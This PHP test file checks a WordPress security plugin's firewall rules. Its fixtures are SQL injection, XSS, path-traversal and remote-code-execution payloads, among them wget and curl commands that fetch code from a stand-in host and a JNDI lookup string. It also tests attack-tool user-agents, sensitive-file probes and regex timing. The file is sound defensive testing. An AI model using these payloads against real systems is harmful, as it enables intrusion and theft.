<?php
/**
 * Firewall rule tests.
 *
 * @package TowerHound
 */

use PHPUnit\Framework\TestCase;
use TowerHound\Firewall\Rules;

/**
 * Attack payloads must match; ordinary input must not.
 */
final class FirewallRulesTest extends TestCase {

	/**
	 * Attack payloads with the category they belong to.
	 *
	 * @return array
	 */
	public function attacks() {
		return array(
			array( "1' UNION SELECT user_pass FROM wp_users-- -", 'sqli' ),
			array( '1 UNION/**/ALL/**/SELECT 1,2,3', 'sqli' ),
			array( "1' or '1'='1", 'sqli' ),
			array( 'x" OR "a"="a', 'sqli' ),
			array( '1 or 1=1--', 'sqli' ),
			array( '1 AND SLEEP(5)', 'sqli' ),
			array( '1; DROP TABLE wp_users', 'sqli' ),
			array( "1 AND extractvalue(1,concat(0x7e,version()))", 'sqli' ),
			array( 'SELECT table_name FROM information_schema.tables', 'sqli' ),
			array( '<script>alert(1)</script>', 'xss' ),
			array( '%3Cscript%3Ealert(1)%3C/script%3E', 'xss' ),
			array( '%253Cscript%253E', 'xss' ),
			array( '<img src=x onerror=alert(1)>', 'xss' ),
			array( '<svg/onload=alert(1)>', 'xss' ),
			array( 'javascript:alert(document.domain)', 'xss' ),
			array( '<iframe src="https://evil.example">', 'xss' ),
			array( '../../../../etc/passwd', 'lfi' ),
			array( '..\\..\\windows\\win.ini', 'lfi' ),
			array( '../wp-config.php', 'lfi' ),
			array( 'php://filter/convert.base64-encode/resource=index.php', 'lfi' ),
			array( '/proc/self/environ', 'lfi' ),
			array( '/etc//passwd', 'lfi' ),
			array( '/etc/./passwd', 'lfi' ),
			array( '/etc/.//./passwd', 'lfi' ),
			array( '/proc//self/environ', 'lfi' ),
			array( '..//..//config', 'lfi' ),
			array( 'x/../../wp-content/../wp-config.php', 'lfi' ),
			array( "x') || ( 'a' like 'a", 'sqli' ),
			array( '<a href="x" title=\'y\' onclick = "z">', 'xss' ),
			array( 'a/*b*/<script/*c*/>', 'xss' ),
			array( '<?php system("id"); ?>', 'rce' ),
			array( ';wget http://evil.example/x.sh', 'rce' ),
			array( '$(curl http://evil.example)', 'rce' ),
			array( 'O:8:"stdClass":0:{}', 'rce' ),
			array( '${jndi:ldap://evil.example/a}', 'rce' ),
		);
	}

	/**
	 * Input that ordinary visitors send.
	 *
	 * @return array
	 */
	public function benign() {
		return array(
			array( 'hello world' ),
			array( "don't stop me now" ),
			array( 'rock & roll; or 2 = 3' ),
			array( "it's 1=1 math" ),
			array( 'one or two = three' ),
			array( 'Great post! I would say it is 50/50 -- really. Email me: jane@example.com #thanks' ),
			array( 'The European Union selected a new committee.' ),
			array( 'Select your size from the dropdown; update your cart.' ),
			array( 'a/b/c.html' ),
			array( 'https://example.com/page?ref=newsletter&utm_source=mail' ),
			array( 'Price: $10 (incl. tax), 20% off' ),
			array( 'C:\\Users\\Public\\file.txt' ),
			array( 'I love JavaScript: it is great' ),
			array( 'Use <strong>bold</strong> and <em>italic</em> text' ),
			array( '{"title":"Hello","content":"World"}' ),
			array( 'Café menu — crème brûlée, naïve résumé' ),
			array( 'user@example.com' ),
			array( '12345' ),
			array( 'Click on "Save" to continue' ),
		);
	}

	/**
	 * @dataProvider attacks
	 *
	 * @param string $payload  Payload.
	 * @param string $category Expected category.
	 */
	public function test_attack_is_matched( $payload, $category ) {
		$hit = Rules::match( $payload, Rules::parameter_rules() );
		$this->assertNotNull( $hit, $payload );
		$this->assertSame( $category, $hit['category'], $payload );
	}

	/**
	 * @dataProvider benign
	 *
	 * @param string $value Ordinary input.
	 */
	public function test_benign_input_passes( $value ) {
		$this->assertNull( Rules::match( $value, Rules::parameter_rules() ), $value );
	}

	public function test_attack_tool_user_agent() {
		$this->assertNotNull( Rules::match( 'sqlmap/1.7.2#stable (https://sqlmap.org)', Rules::agent_rules() ) );
		$this->assertNull( Rules::match( 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36', Rules::agent_rules() ) );
	}

	public function test_sensitive_file_probe() {
		$this->assertNotNull( Rules::match( '/.env', Rules::path_rules() ) );
		$this->assertNotNull( Rules::match( '/wp-config.php.bak', Rules::path_rules() ) );
		$this->assertNotNull( Rules::match( '/.git/config', Rules::path_rules() ) );
		$this->assertNull( Rules::match( '/blog/2026/12/hello-world/', Rules::path_rules() ) );
		$this->assertNull( Rules::match( '/wp-json/wp/v2/posts', Rules::path_rules() ) );
	}

	/**
	 * Every pattern on 64 KB that are made to keep it busy.
	 */
	public function test_no_pattern_takes_long() {
		$size   = 65536;
		$starts = array(
			"'or", "'or ", "' ", 'or 1=', 'or 1', 'union ', 'union all ', 'sleep(1', 'benchmark(1', 'concat(', 'updatexml ', 'into ', '; ', ';insert into a ', ';update a set b ', '< ', '<a ',
			'<a onload ', '<a onload', 'javascript:a ', 'javascript:', '../', '../a', '/etc', '/etc/', '..//', '/./', 'etc/./', '` ', '$(', 'O:1:"a', '/*', '/* ', 'document ', 'eval( ', '${ ',
			'/wp-config.php', '/.env.a', 'data:', "\0", '%25',
		);
		$rules  = array_merge( Rules::parameter_rules(), Rules::path_rules(), Rules::agent_rules() );
		$rules  = array_column( $rules, null, 2 ); // Each pattern once.
		$took   = array();
		foreach ( $starts as $start ) {
			foreach ( array( $start, $start . str_repeat( ' ', 300 ), $start . str_repeat( 'a', 300 ), $start . str_repeat( ' ', $size ), $start . str_repeat( 'a', $size ), $start . str_repeat( '1', $size ) ) as $unit ) {
				$text = substr( str_repeat( $unit, (int) ceil( $size / strlen( $unit ) ) ), 0, $size );
				foreach ( array( '', "='", '(' ) as $end ) {
					foreach ( $rules as $rule ) {
						$milliseconds = $this->time( $text . $end, $rule );
						if ( $milliseconds > 100 ) {
							$took[] = $rule[0] . ' on ' . substr( $unit, 0, 20 ) . $end . ': ' . $milliseconds;
						}
					}
				}
			}
		}
		$this->assertSame( array(), $took );
	}

	/**
	 * Shortest of up to three attempts, because the computer may be busy with something else.
	 *
	 * @param string $text Text.
	 * @param array  $rule Rule.
	 * @return float Milliseconds.
	 */
	private function time( $text, array $rule ) {
		$best = INF;
		for ( $i = 0; $i < 3 && $best > 100; $i++ ) {
			$began = microtime( true );
			Rules::match( $text, array( $rule ) );
			$best = min( $best, 1000 * ( microtime( true ) - $began ) );
		}
		return $best;
	}

	public function test_a_pattern_that_gives_up_has_not_found_nothing() {
		$old = (string) ini_get( 'pcre.backtrack_limit' );
		ini_set( 'pcre.backtrack_limit', '10' );
		try {
			$hit = Rules::match( str_repeat( 'ab', 1000 ) . 'c.', array( array( 'x', 'x', '/(*NO_JIT)(?:a|b|ab)*c$/' ) ) );
			$this->assertSame( Rules::LIMIT, $hit['category'] );
		} finally {
			ini_set( 'pcre.backtrack_limit', $old );
		}
	}
}
